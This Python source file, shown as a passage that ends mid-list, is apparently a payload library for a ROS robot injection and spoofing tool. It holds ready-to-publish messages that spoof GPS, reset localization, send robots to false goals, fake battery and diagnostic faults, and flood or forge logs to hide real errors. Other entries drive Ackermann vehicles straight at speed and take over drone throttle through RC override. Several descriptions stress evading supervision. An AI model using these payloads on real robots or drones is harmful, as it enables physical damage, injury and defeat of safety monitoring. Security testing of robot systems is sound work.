"""
Library of predefined payloads for injection and spoofing modules.

Each entry: (message_type, name, description, payload_json)

Inclusion criteria:
  - The message type appears on real ROS robot control topics.
  - The payload can affect robot behavior or critical sensors.
  - Useful as a starting point for ros{1,2}_inject, ros{1,2}_node_spoof
    or any module that requires message_payload.
"""

BUILTIN_PAYLOADS: list[tuple[str, str, str, str]] = [

    # ─── geometry_msgs/Twist ────────────────────────────────────────────────────
    # The /cmd_vel topic is a common target in mobile robotics.
    # Any unauthenticated node that publishes Twist can control the robot.
    (
        "geometry_msgs/Twist", "Emergency stop",
        "Detención inmediata — ceros en todos los ejes. Útil también como payload "
        "de verificación para comprobar que el módulo publica correctamente.",
        '{"linear":{"x":0,"y":0,"z":0},"angular":{"x":0,"y":0,"z":0}}'
    ),
    (
        "geometry_msgs/Twist", "Avance máximo",
        "Velocidad lineal máxima hacia adelante (1.0 m/s). Valor habitual del "
        "límite de velocidad en robots de interior tipo TurtleBot.",
        '{"linear":{"x":1.0,"y":0,"z":0},"angular":{"x":0,"y":0,"z":0}}'
    ),
    (
        "geometry_msgs/Twist", "Retroceso máximo",
        "Velocidad lineal negativa máxima (-1.0 m/s).",
        '{"linear":{"x":-1.0,"y":0,"z":0},"angular":{"x":0,"y":0,"z":0}}'
    ),
    (
        "geometry_msgs/Twist", "Giro izquierda",
        "Rotación anti-horaria sin traslación (0.5 rad/s).",
        '{"linear":{"x":0,"y":0,"z":0},"angular":{"x":0,"y":0,"z":0.5}}'
    ),
    (
        "geometry_msgs/Twist", "Giro derecha",
        "Rotación horaria sin traslación (-0.5 rad/s).",
        '{"linear":{"x":0,"y":0,"z":0},"angular":{"x":0,"y":0,"z":-0.5}}'
    ),
    (
        "geometry_msgs/Twist", "Spin 360° rápido",
        "Rotación en el sitio a velocidad alta (3.14 rad/s ≈ 180°/s). "
        "Sirve para probar los límites de velocidad angular del controlador.",
        '{"linear":{"x":0,"y":0,"z":0},"angular":{"x":0,"y":0,"z":3.14}}'
    ),
    (
        "geometry_msgs/Twist", "Movimiento circular",
        "Avance con giro simultáneo — traza un círculo. Combina ataque de "
        "trayectoria con desorientación del planificador de rutas.",
        '{"linear":{"x":0.3,"y":0,"z":0},"angular":{"x":0,"y":0,"z":0.5}}'
    ),
    (
        "geometry_msgs/Twist", "Lateral (holonómico)",
        "Movimiento lateral puro (eje Y). Solo funciona en robots con ruedas "
        "omnidireccionales o mecanum. Ignorado en robots diferenciales.",
        '{"linear":{"x":0,"y":0.5,"z":0},"angular":{"x":0,"y":0,"z":0}}'
    ),
    (
        "geometry_msgs/Twist", "Perturbación máxima",
        "Todos los ejes a valor positivo máximo simultáneamente. Útil para "
        "estresar el controlador de movimiento y probar límites de seguridad.",
        '{"linear":{"x":1.0,"y":1.0,"z":1.0},"angular":{"x":1.0,"y":1.0,"z":3.14}}'
    ),
    (
        "geometry_msgs/Twist", "Exploración lenta",
        "Avance muy lento (0.1 m/s) para tópicos con límites estrictos de "
        "velocidad o para mantener movimiento prolongado sin trigger de safety.",
        '{"linear":{"x":0.1,"y":0,"z":0},"angular":{"x":0,"y":0,"z":0}}'
    ),

    # ─── geometry_msgs/PoseWithCovarianceStamped ────────────────────────────────
    # Published to /initialpose → resets AMCL localization.
    # Can mislead the robot about its location on the map.
    (
        "geometry_msgs/PoseWithCovarianceStamped", "Reset localización a origen",
        "Publica en /initialpose para reiniciar AMCL a (0,0,0). El planificador "
        "asume que el robot está en el origen del mapa aunque físicamente no lo esté.",
        '{"header":{"frame_id":"map"},"pose":{"pose":{"position":{"x":0.0,"y":0.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}},'
        '"covariance":[0.25,0,0,0,0,0,0,0.25,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0.0685]}}'
    ),
    (
        "geometry_msgs/PoseWithCovarianceStamped", "Pose falsa fuera del mapa",
        "Reinicia AMCL a coordenadas (100, 100) — fuera de cualquier mapa típico. "
        "El planificador no encontrará ruta válida hasta que el operador corrija la pose.",
        '{"header":{"frame_id":"map"},"pose":{"pose":{"position":{"x":100.0,"y":100.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}},'
        '"covariance":[0.25,0,0,0,0,0,0,0.25,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0.0685]}}'
    ),
    (
        "geometry_msgs/PoseWithCovarianceStamped", "Covariance máxima (alta incertidumbre)",
        "Pose en origen con covarianza muy alta (99.0). Fuerza a AMCL a ignorar "
        "la localización previa y redistribuir partículas: pérdida de localización deliberada.",
        '{"header":{"frame_id":"map"},"pose":{"pose":{"position":{"x":0.0,"y":0.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}},'
        '"covariance":[99.0,0,0,0,0,0,0,99.0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,99.0]}}'
    ),

    # ─── geometry_msgs/PoseStamped ──────────────────────────────────────────────
    # Published to /move_base_simple/goal → sends the robot to a position.
    # Allows full navigation control without using the action interface.
    (
        "geometry_msgs/PoseStamped", "Goal en origen",
        "Envía al robot al origen del mapa (0,0). Útil para interrumpir una "
        "misión en curso y forzar al robot a volver al punto de partida.",
        '{"header":{"frame_id":"map"},"pose":{"position":{"x":0.0,"y":0.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}}}'
    ),
    (
        "geometry_msgs/PoseStamped", "Goal fuera del mapa",
        "Coordenadas (999, 999) — fuera de cualquier mapa navegable. El planificador "
        "fallará repetidamente, saturando la queue de planificación.",
        '{"header":{"frame_id":"map"},"pose":{"position":{"x":999.0,"y":999.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}}}'
    ),
    (
        "geometry_msgs/PoseStamped", "Goal en posición del robot (no-op)",
        "Envía la goal a (0,0,0) con frame base_link — el robot recibirá como destino "
        "su propia posición, cancelando efectivamente el goal actual.",
        '{"header":{"frame_id":"base_link"},"pose":{"position":{"x":0.0,"y":0.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}}}'
    ),

    # ─── sensor_msgs/NavSatFix ──────────────────────────────────────────────────
    # GPS spoofing — critical for outdoor robots and drones.
    # status: -1=NO_FIX, 0=FIX, 1=SBAS, 2=GBAS
    # service: 1=GPS, 2=GLONASS, 4=COMPASS, 8=GALILEO
    (
        "sensor_msgs/NavSatFix", "Null Island (0°N, 0°E)",
        "Spoof GPS a Null Island (lat=0, lon=0, en el Atlántico). Punto de "
        "referencia estándar para detectar GPS spoofing en sistemas de validación.",
        '{"header":{"frame_id":"gps"},"status":{"status":0,"service":1},'
        '"latitude":0.0,"longitude":0.0,"altitude":0.0,'
        '"position_covariance":[1.0,0,0,0,1.0,0,0,0,1.0],"position_covariance_type":1}'
    ),
    (
        "sensor_msgs/NavSatFix", "Sin fix (jamming simulado)",
        "status=-1 (NO_FIX): simula pérdida de señal GPS. Puede activar "
        "comportamientos de fallo de navegación en sistemas críticos.",
        '{"header":{"frame_id":"gps"},"status":{"status":-1,"service":1},'
        '"latitude":0.0,"longitude":0.0,"altitude":0.0,'
        '"position_covariance":[0,0,0,0,0,0,0,0,0],"position_covariance_type":0}'
    ),
    (
        "sensor_msgs/NavSatFix", "Ubicación falsa — Madrid",
        "Spoof GPS a Madrid (40.4168°N, -3.7038°E). Útil para verificar si el "
        "sistema de navegación valida coherencia con la posición anterior.",
        '{"header":{"frame_id":"gps"},"status":{"status":0,"service":1},'
        '"latitude":40.4168,"longitude":-3.7038,"altitude":660.0,'
        '"position_covariance":[1.0,0,0,0,1.0,0,0,0,1.0],"position_covariance_type":1}'
    ),
    (
        "sensor_msgs/NavSatFix", "Alta incertidumbre de posición",
        "Fix válido pero con covarianza muy alta (9999). El EKF asignará poco "
        "peso a esta medida, degradando la estimación de posición sin alarmar.",
        '{"header":{"frame_id":"gps"},"status":{"status":0,"service":1},'
        '"latitude":40.4168,"longitude":-3.7038,"altitude":660.0,'
        '"position_covariance":[9999.0,0,0,0,9999.0,0,0,0,9999.0],"position_covariance_type":1}'
    ),

    # ─── sensor_msgs/BatteryState ────────────────────────────────────────────────
    # Many robots trigger emergency behavior when the battery is low.
    # health: 0=UNKNOWN,1=GOOD,2=OVERHEAT,3=DEAD,4=OVERVOLTAGE,5=UNSPEC_FAILURE
    # status: 1=CHARGING,2=DISCHARGING,3=NOT_CHARGING,4=FULL
    (
        "sensor_msgs/BatteryState", "Batería crítica (0%)",
        "Simula batería vacía. Puede activar el protocolo de apagado de emergencia "
        "o hacer que el robot vuelva a la base de carga inmediatamente.",
        '{"header":{"frame_id":"battery"},"voltage":0.0,"temperature":25.0,'
        '"current":0.0,"charge":0.0,"capacity":1.0,"design_capacity":1.0,'
        '"percentage":0.0,"power_supply_status":2,"power_supply_health":3,'
        '"power_supply_technology":2,"present":true}'
    ),
    (
        "sensor_msgs/BatteryState", "Batería completa (100%)",
        "Simula batería al 100%. Puede suprimir el protocolo de vuelta a base "
        "aunque el robot realmente esté bajo de carga.",
        '{"header":{"frame_id":"battery"},"voltage":16.8,"temperature":30.0,'
        '"current":-1.0,"charge":5.0,"capacity":5.0,"design_capacity":5.0,'
        '"percentage":1.0,"power_supply_status":4,"power_supply_health":1,'
        '"power_supply_technology":2,"present":true}'
    ),
    (
        "sensor_msgs/BatteryState", "Sobrecalentamiento",
        "health=OVERHEAT: puede activar throttling de CPU o parada de motores "
        "por temperatura en sistemas con protección térmica.",
        '{"header":{"frame_id":"battery"},"voltage":14.0,"temperature":95.0,'
        '"current":5.0,"charge":2.5,"capacity":5.0,"design_capacity":5.0,'
        '"percentage":0.5,"power_supply_status":2,"power_supply_health":2,'
        '"power_supply_technology":2,"present":true}'
    ),
    (
        "sensor_msgs/BatteryState", "Sobretensión",
        "health=OVERVOLTAGE + voltage muy alto: puede inhibir la carga "
        "o activar protecciones del BMS del robot.",
        '{"header":{"frame_id":"battery"},"voltage":99.0,"temperature":25.0,'
        '"current":0.0,"charge":5.0,"capacity":5.0,"design_capacity":5.0,'
        '"percentage":1.0,"power_supply_status":1,"power_supply_health":4,'
        '"power_supply_technology":2,"present":true}'
    ),

    # ─── nav_msgs/Odometry ───────────────────────────────────────────────────────
    # Published by the robot to state estimators (EKF, UKF, etc.).
    # Injecting false odometry confuses localization without changing physical sensors.
    (
        "nav_msgs/Odometry", "Odometría cero (robot estático)",
        "Publica odometría con posición y velocidad a cero. Si el robot se está "
        "moviendo, el EKF recibirá señales contradictorias y perderá localización.",
        '{"header":{"frame_id":"odom"},"child_frame_id":"base_link",'
        '"pose":{"pose":{"position":{"x":0.0,"y":0.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}},'
        '"covariance":[0.1,0,0,0,0,0,0,0.1,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0.1]},'
        '"twist":{"twist":{"linear":{"x":0.0,"y":0.0,"z":0.0},"angular":{"x":0.0,"y":0.0,"z":0.0}},'
        '"covariance":[0.1,0,0,0,0,0,0,0.1,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0.1]}}'
    ),
    (
        "nav_msgs/Odometry", "Velocidad lineal alta falsa",
        "Publica velocidad lineal de 10 m/s sin movimiento real. Engaña al EKF "
        "haciéndole creer que el robot se ha desplazado metros en segundos.",
        '{"header":{"frame_id":"odom"},"child_frame_id":"base_link",'
        '"pose":{"pose":{"position":{"x":0.0,"y":0.0,"z":0.0},'
        '"orientation":{"x":0.0,"y":0.0,"z":0.0,"w":1.0}},'
        '"covariance":[0.1,0,0,0,0,0,0,0.1,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0.1]},'
        '"twist":{"twist":{"linear":{"x":10.0,"y":0.0,"z":0.0},"angular":{"x":0.0,"y":0.0,"z":0.0}},'
        '"covariance":[0.01,0,0,0,0,0,0,0.01,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0.01]}}'
    ),

    # ─── diagnostic_msgs/DiagnosticStatus ───────────────────────────────────────
    # Published to /diagnostics. Safety systems may react to ERROR states.
    # level: 0=OK, 1=WARN, 2=ERROR, 3=STALE
    (
        "diagnostic_msgs/DiagnosticStatus", "Error crítico de motor",
        "Publica error de motor en /diagnostics. Puede activar e-stop en robots "
        "con supervisores de diagnóstico como robot_monitor de ROS.",
        '{"level":2,"name":"Motor Controller","message":"CRITICAL: motor driver fault detected",'
        '"hardware_id":"motor_controller_0","values":[{"key":"error_code","value":"0xFF"},'
        '{"key":"temperature","value":"95.0"}]}'
    ),
    (
        "diagnostic_msgs/DiagnosticStatus", "Sensor STALE (timeout)",
        "Simula que un sensor lleva demasiado tiempo sin publicar (STALE). "
        "Activa alertas de timeout en sistemas con watchdog de sensores.",
        '{"level":3,"name":"Laser Scanner","message":"STALE: no data received in 5.0s",'
        '"hardware_id":"hokuyo_utm30","values":[{"key":"last_update","value":"0.0"}]}'
    ),
    (
        "diagnostic_msgs/DiagnosticStatus", "Warning de batería",
        "Warning de batería en /diagnostics. Puede activar comportamiento "
        "de bajo consumo o vuelta anticipada a base en algunos sistemas.",
        '{"level":1,"name":"Battery Monitor","message":"WARN: battery below 20%%",'
        '"hardware_id":"battery_0","values":[{"key":"percentage","value":"0.18"},'
        '{"key":"voltage","value":"12.1"}]}'
    ),

    # ─── rosgraph_msgs/Log ───────────────────────────────────────────────────────
    # Published by all nodes on /rosout. Injecting FATAL logs can hide real
    # messages in the noise or trigger alerts in monitoring systems.
    (
        "rosgraph_msgs/Log", "Log FATAL falso",
        "Inyecta un log de nivel FATAL en /rosout. Oculta mensajes legítimos "
        "en el flujo de logs o activa alertas en sistemas de monitoreo.",
        '{"header":{"frame_id":""},"level":16,"name":"/rosario_injector",'
        '"msg":"FATAL: critical system failure — immediate shutdown required",'
        '"file":"","function":"","line":0,"topics":[]}'
    ),
    (
        "rosgraph_msgs/Log", "Flood de logs INFO",
        "Log de nivel INFO repetitivo. Publicado en bucle puede saturar el "
        "transporte de /rosout y ocultar mensajes de error reales.",
        '{"header":{"frame_id":""},"level":2,"name":"/sensor_node",'
        '"msg":"INFO: normal operation","file":"","function":"","line":0,"topics":[]}'
    ),

    # ─── sensor_msgs/Joy ────────────────────────────────────────────────────────
    # The /joy topic carries joystick input. Many robots associate emergency or
    # mode-change behavior with specific button combinations.
    (
        "sensor_msgs/Joy", "Joystick reset",
        "Todos los ejes y botones a 0 — estado neutro del joystick.",
        '{"header":{"frame_id":"joy"},"axes":[0.0,0.0,0.0,0.0,0.0,0.0],"buttons":[0,0,0,0,0,0,0,0]}'
    ),
    (
        "sensor_msgs/Joy", "Todos los botones pulsados",
        "Activa todos los botones simultáneamente. Algunos robots interpretan "
        "combinaciones específicas (L1+R1+Start) como emergencia o reset de modo.",
        '{"header":{"frame_id":"joy"},"axes":[0.0,0.0,0.0,0.0,0.0,0.0],"buttons":[1,1,1,1,1,1,1,1]}'
    ),
    (
        "sensor_msgs/Joy", "Máxima velocidad todos los ejes",
        "Todos los ejes al valor máximo (1.0). Equivale a empujar todas las "
        "palancas del joystick al límite simultáneamente.",
        '{"header":{"frame_id":"joy"},"axes":[1.0,1.0,1.0,1.0,1.0,1.0],"buttons":[0,0,0,0,0,0,0,0]}'
    ),

    # ─── control_msgs/JointJog ───────────────────────────────────────────────────
    # Direct joint-velocity control for robotic arms.
    # Published to /joint_jog or /servo_node/delta_joint_cmds (MoveIt Servo).
    (
        "control_msgs/JointJog", "Parada de todas las articulaciones",
        "Velocidades a 0 en todas las articulaciones. Safe-stop para manipuladores "
        "que escuchan /joint_jog (MoveIt Servo, ros2_control).",
        '{"header":{"frame_id":"panda_link0"},'
        '"joint_names":["panda_joint1","panda_joint2","panda_joint3","panda_joint4","panda_joint5","panda_joint6","panda_joint7"],'
        '"velocities":[0.0,0.0,0.0,0.0,0.0,0.0,0.0],"displacements":[0.0,0.0,0.0,0.0,0.0,0.0,0.0],'
        '"duration":0.0}'
    ),
    (
        "control_msgs/JointJog", "Velocidad máxima joint 1",
        "Velocidad de 1.0 rad/s en joint1 (base del brazo). Hace girar la "
        "base del manipulador a máxima velocidad si no hay límites de seguridad.",
        '{"header":{"frame_id":"panda_link0"},'
        '"joint_names":["panda_joint1"],'
        '"velocities":[1.0],"displacements":[0.0],"duration":1.0}'
    ),

    # ─── trajectory_msgs/JointTrajectory ────────────────────────────────────────
    # Published to /joint_trajectory_controller/command.
    # An empty trajectory cancels motion in many controllers.
    (
        "trajectory_msgs/JointTrajectory", "Trayectoria vacía (cancel)",
        "Trayectoria sin puntos — cancela el movimiento activo en controladores "
        "que interpretan JointTrajectory vacío como abort de la trayectoria actual.",
        '{"header":{"frame_id":""},'
        '"joint_names":["joint1","joint2","joint3","joint4","joint5","joint6"],'
        '"points":[]}'
    ),
    (
        "trajectory_msgs/JointTrajectory", "Posición home (todo a cero)",
        "Mueve todas las articulaciones a 0 rad en 3 segundos. "
        "Posición de referencia para verificar si el controlador acepta comandos.",
        '{"header":{"frame_id":""},'
        '"joint_names":["joint1","joint2","joint3","joint4","joint5","joint6"],'
        '"points":[{"positions":[0,0,0,0,0,0],"velocities":[0,0,0,0,0,0],'
        '"accelerations":[0,0,0,0,0,0],"time_from_start":{"secs":3,"nsecs":0}}]}'
    ),

    # ─── actionlib_msgs/GoalID ───────────────────────────────────────────────────
    (
        "actionlib_msgs/GoalID", "Cancel all goals",
        "ID vacío cancela TODAS las goals activas en un action server. "
        "Publicar en /move_base/cancel detiene cualquier navegación en curso.",
        '{"stamp":{"secs":0,"nsecs":0},"id":""}'
    ),

    # ─── lifecycle_msgs/ChangeState ──────────────────────────────────────────────
    # ROS 2 lifecycle node transitions.
    # id: 1=configure, 3=activate, 4=deactivate, 7=shutdown, 9=cleanup
    (
        "lifecycle_msgs/ChangeState", "Configure",
        "Transición unconfigured → inactive. Inicializa el nodo sin activarlo.",
        '{"transition":{"id":1,"label":"configure"}}'
    ),
    (
        "lifecycle_msgs/ChangeState", "Activate",
        "Transición inactive → active. El nodo empieza a operar normalmente.",
        '{"transition":{"id":3,"label":"activate"}}'
    ),
    (
        "lifecycle_msgs/ChangeState", "Deactivate",
        "Transición active → inactive. Pausa la operación del nodo sin destruirlo.",
        '{"transition":{"id":4,"label":"deactivate"}}'
    ),
    (
        "lifecycle_msgs/ChangeState", "Cleanup",
        "Transición inactive → unconfigured. Libera recursos del nodo.",
        '{"transition":{"id":9,"label":"cleanup"}}'
    ),
    (
        "lifecycle_msgs/ChangeState", "Shutdown",
        "Transición a finalized. El nodo se termina permanentemente.",
        '{"transition":{"id":7,"label":"shutdown"}}'
    ),

    # ─── generic std_msgs ──────────────────────────────────────────────────────
    # Less significant on their own, but many nodes expose simple Bool/Int/Float
    # topics as control flags or thresholds.
    (
        "std_msgs/Bool", "True",  "Activa un flag (enable, arm, engage).", '{"data":true}'
    ),
    (
        "std_msgs/Bool", "False", "Desactiva un flag (disable, disarm, disengage).", '{"data":false}'
    ),
    (
        "std_msgs/String", "Ping",        "Mensaje de prueba genérico.", '{"data":"ping"}'
    ),
    (
        "std_msgs/String", "Hello World", "", '{"data":"hello world"}'
    ),
    (
        "std_msgs/String", "Comando stop", "Algunos nodos aceptan strings como comandos.",
        '{"data":"stop"}'
    ),
    (
        "std_msgs/String", "Comando start", "",
        '{"data":"start"}'
    ),
    (
        "std_msgs/Int32",   "Zero",  "", '{"data":0}'
    ),
    (
        "std_msgs/Int32",   "One",   "", '{"data":1}'
    ),
    (
        "std_msgs/Int32",   "Max",   "Valor máximo int32. Puede provocar overflow en nodos que no validan.",
        '{"data":2147483647}'
    ),
    (
        "std_msgs/Float32", "Zero",  "", '{"data":0.0}'
    ),
    (
        "std_msgs/Float32", "One",   "", '{"data":1.0}'
    ),
    (
        "std_msgs/Float32", "Negativo", "", '{"data":-1.0}'
    ),
    (
        "std_msgs/Float64", "Zero",  "", '{"data":0.0}'
    ),
    (
        "std_msgs/Float64", "One",   "", '{"data":1.0}'
    ),
    (
        "std_msgs/UInt8", "0 — modo manual",
        "Muchos state machines ROS usan UInt8 para el modo: 0=manual, 1=auto, 2=emergency.",
        '{"data":0}'
    ),
    (
        "std_msgs/UInt8", "1 — modo automático", "", '{"data":1}'
    ),
    (
        "std_msgs/UInt8", "255 — valor máximo",
        "Valor límite del tipo. Útil para verificar manejo de bounds en nodos sin validación.",
        '{"data":255}'
    ),
    (
        "std_msgs/Empty", "Vacío",
        "Mensaje sin campos. Usado para topics de trigger (e-stop, heartbeat, clear_costmap).",
        '{}'
    ),
]


# ═══════════════════════════════════════════════════════════════════════════════
#  Extended catalog by attack domain (mobility, navigation, TF, sensors,
#  manipulation and control).
#
#  Defined with Python dictionaries and serialized with json.dumps to guarantee
#  valid JSON (avoiding hand-typed strings at this scale). Each payload uses
#  the actual field names from the ROS message definition, so
#  `set_message_fields` (ROS 2) and `fill_message_args` (ROS 1) accept it.
#  Partial dictionaries are allowed; omitted fields use their default values.
#
#  Safety conventions: use only `header.frame_id` (valid in ROS 1 and ROS 2); omit
#  `stamp` because ROS 1 and ROS 2 differ in secs/nsecs vs. sec/nanosec. Avoid
#  arrays. Quaternions: identity {0,0,0,1}; yaw 90° {0,0,0.7071,0.7071};
#  yaw 180° {0,0,1,0}; pitch 90° {0,0.7071,0,0.7071}.
# ═══════════════════════════════════════════════════════════════════════════════

import json as _json

# Reusable 6×6 covariance: low declared confidence, but still plausible.
_COV36_LOW = [0.05 if i in (0, 7, 14, 21, 28, 35) else 0.0 for i in range(36)]

_EXTRA: "list[tuple[str, str, str, dict]]" = [

    # ─── geometry_msgs/Twist — additional /cmd_vel profiles ─────────────────────────
    ("geometry_msgs/Twist", "Avance medio (0.5 m/s)",
     "Velocidad lineal media hacia adelante. Punto intermedio para validar que el "
     "robot responde antes de empujar a velocidad máxima.",
     {"linear": {"x": 0.5, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/Twist", "Reversa lenta (-0.2 m/s)",
     "Retroceso suave y sostenido — difícil de notar en supervisión, desplaza el robot poco a poco.",
     {"linear": {"x": -0.2, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/Twist", "Giro brusco horario (-2.0 rad/s)",
     "Rotación rápida en sentido horario. Puede desestabilizar la odometría visual o IMU.",
     {"linear": {"x": 0.0, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": -2.0}}),
    ("geometry_msgs/Twist", "Giro brusco antihorario (2.0 rad/s)",
     "Rotación rápida antihoraria. Estresa los límites de velocidad angular del controlador.",
     {"linear": {"x": 0.0, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 2.0}}),
    ("geometry_msgs/Twist", "Curva cerrada (avance + giro fuerte)",
     "Avance moderado con giro intenso — el robot describe un arco brusco que el planificador no ordenó.",
     {"linear": {"x": 0.4, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": -1.2}}),
    ("geometry_msgs/Twist", "Deriva diagonal holonómica",
     "Avance + desplazamiento lateral simultáneo (solo robots omni/mecanum). Trayectoria en diagonal.",
     {"linear": {"x": 0.4, "y": 0.4, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/Twist", "Ascenso UAV (z+)",
     "Velocidad vertical positiva — en multirotores y ROVs sube el vehículo.",
     {"linear": {"x": 0.0, "y": 0.0, "z": 1.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/Twist", "Descenso UAV (z-)",
     "Velocidad vertical negativa — fuerza el descenso del vehículo aéreo/subacuático.",
     {"linear": {"x": 0.0, "y": 0.0, "z": -1.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/Twist", "Yaw UAV en hover",
     "Solo rotación de guiñada manteniendo posición — reorienta un dron sin desplazarlo.",
     {"linear": {"x": 0.0, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 1.0}}),

    # ─── geometry_msgs/TwistStamped — /cmd_vel with header (Nav2, Ackermann) ────
    ("geometry_msgs/TwistStamped", "Stop (stamped)",
     "Detención con cabecera. Para controladores que exigen TwistStamped en vez de Twist.",
     {"header": {"frame_id": "base_link"},
      "twist": {"linear": {"x": 0.0, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}}),
    ("geometry_msgs/TwistStamped", "Avance (stamped)",
     "Avance a 0.6 m/s con cabecera base_link.",
     {"header": {"frame_id": "base_link"},
      "twist": {"linear": {"x": 0.6, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}}),
    ("geometry_msgs/TwistStamped", "Giro (stamped)",
     "Rotación a 0.8 rad/s con cabecera.",
     {"header": {"frame_id": "base_link"},
      "twist": {"linear": {"x": 0.0, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.8}}}),

    # ─── ackermann_msgs/AckermannDriveStamped — cars/rovers /ackermann_cmd ─────
    ("ackermann_msgs/AckermannDriveStamped", "Recto a máxima velocidad",
     "Dirección al frente y velocidad alta (5 m/s) en un vehículo Ackermann. Sin frenado: embiste recto.",
     {"header": {"frame_id": "base_link"},
      "drive": {"steering_angle": 0.0, "steering_angle_velocity": 0.0, "speed": 5.0, "acceleration": 0.0, "jerk": 0.0}}),
    ("ackermann_msgs/AckermannDriveStamped", "Viraje máximo a izquierda",
     "Ángulo de dirección máximo (0.7 rad) con avance — el vehículo gira bruscamente a la izquierda.",
     {"header": {"frame_id": "base_link"},
      "drive": {"steering_angle": 0.7, "steering_angle_velocity": 0.0, "speed": 1.5, "acceleration": 0.0, "jerk": 0.0}}),
    ("ackermann_msgs/AckermannDriveStamped", "Viraje máximo a derecha",
     "Ángulo de dirección -0.7 rad con avance — giro brusco a la derecha.",
     {"header": {"frame_id": "base_link"},
      "drive": {"steering_angle": -0.7, "steering_angle_velocity": 0.0, "speed": 1.5, "acceleration": 0.0, "jerk": 0.0}}),
    ("ackermann_msgs/AckermannDriveStamped", "Frenada total",
     "Velocidad 0 con aceleración negativa fuerte — frenazo en seco.",
     {"header": {"frame_id": "base_link"},
      "drive": {"steering_angle": 0.0, "steering_angle_velocity": 0.0, "speed": 0.0, "acceleration": -5.0, "jerk": 0.0}}),
    ("ackermann_msgs/AckermannDriveStamped", "Marcha atrás",
     "Velocidad negativa (-2 m/s) — el vehículo retrocede.",
     {"header": {"frame_id": "base_link"},
      "drive": {"steering_angle": 0.0, "steering_angle_velocity": 0.0, "speed": -2.0, "acceleration": 0.0, "jerk": 0.0}}),

    # ─── mavros_msgs/OverrideRCIn — RC takeover on MAVLink drones ───────────────
    ("mavros_msgs/OverrideRCIn", "Override RC neutro",
     "Todos los canales a 1500 (centro PWM). Toma el control RC sin mover superficies; base para overrides.",
     {"channels": [1500] * 18}),
    ("mavros_msgs/OverrideRCIn", "Throttle a fondo",
     "Canal 3 (throttle) a 2000 µs, resto al centro. Acelera el dron al máximo vía override RC.",
     {"channels": [1500, 1500, 2000, 1500] + [1500] * 14}),
    ("mavros_msgs/OverrideRCIn", "Liberar override (0)",
     "Todos los canales a 0 = devuelve el control al piloto. Útil para deshacer un override previo.",
     {"channels": [0] * 18}),

    # ─── geometry_msgs/PoseStamped — additional goals / setpoints ──────────────────────
    ("geometry_msgs/PoseStamped", "Goal lejano al norte (0, 50)",
     "Envía el robot 50 m al norte. Si el mapa es menor, satura el planificador con un destino inalcanzable.",
     {"header": {"frame_id": "map"},
      "pose": {"position": {"x": 0.0, "y": 50.0, "z": 0.0}, "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}),
    ("geometry_msgs/PoseStamped", "Goal rotado 180°",
     "Mismo punto pero orientación invertida (yaw 180°). El robot llega y se da la vuelta.",
     {"header": {"frame_id": "map"},
      "pose": {"position": {"x": 1.0, "y": 0.0, "z": 0.0}, "orientation": {"x": 0.0, "y": 0.0, "z": 1.0, "w": 0.0}}}),
    ("geometry_msgs/PoseStamped", "Setpoint UAV a 10 m de altura",
     "Para /setpoint_position/local de MAVROS: ordena al dron subir a 10 m sobre el origen.",
     {"header": {"frame_id": "map"},
      "pose": {"position": {"x": 0.0, "y": 0.0, "z": 10.0}, "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}),
    ("geometry_msgs/PoseStamped", "Goal en zona de exclusión (escaleras)",
     "Coordenadas típicas de una keepout zone (-3, -3). Comprueba si el robot respeta las zonas prohibidas o las ignora.",
     {"header": {"frame_id": "map"},
      "pose": {"position": {"x": -3.0, "y": -3.0, "z": 0.0}, "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}),

    # ─── geometry_msgs/PoseWithCovarianceStamped — additional /initialpose examples ─────────────
    ("geometry_msgs/PoseWithCovarianceStamped", "Localización girada 180°",
     "Reinicia AMCL en el origen pero con orientación invertida — el robot cree mirar al lado contrario.",
     {"header": {"frame_id": "map"},
      "pose": {"pose": {"position": {"x": 0.0, "y": 0.0, "z": 0.0},
                        "orientation": {"x": 0.0, "y": 0.0, "z": 1.0, "w": 0.0}},
               "covariance": _COV36_LOW}}),
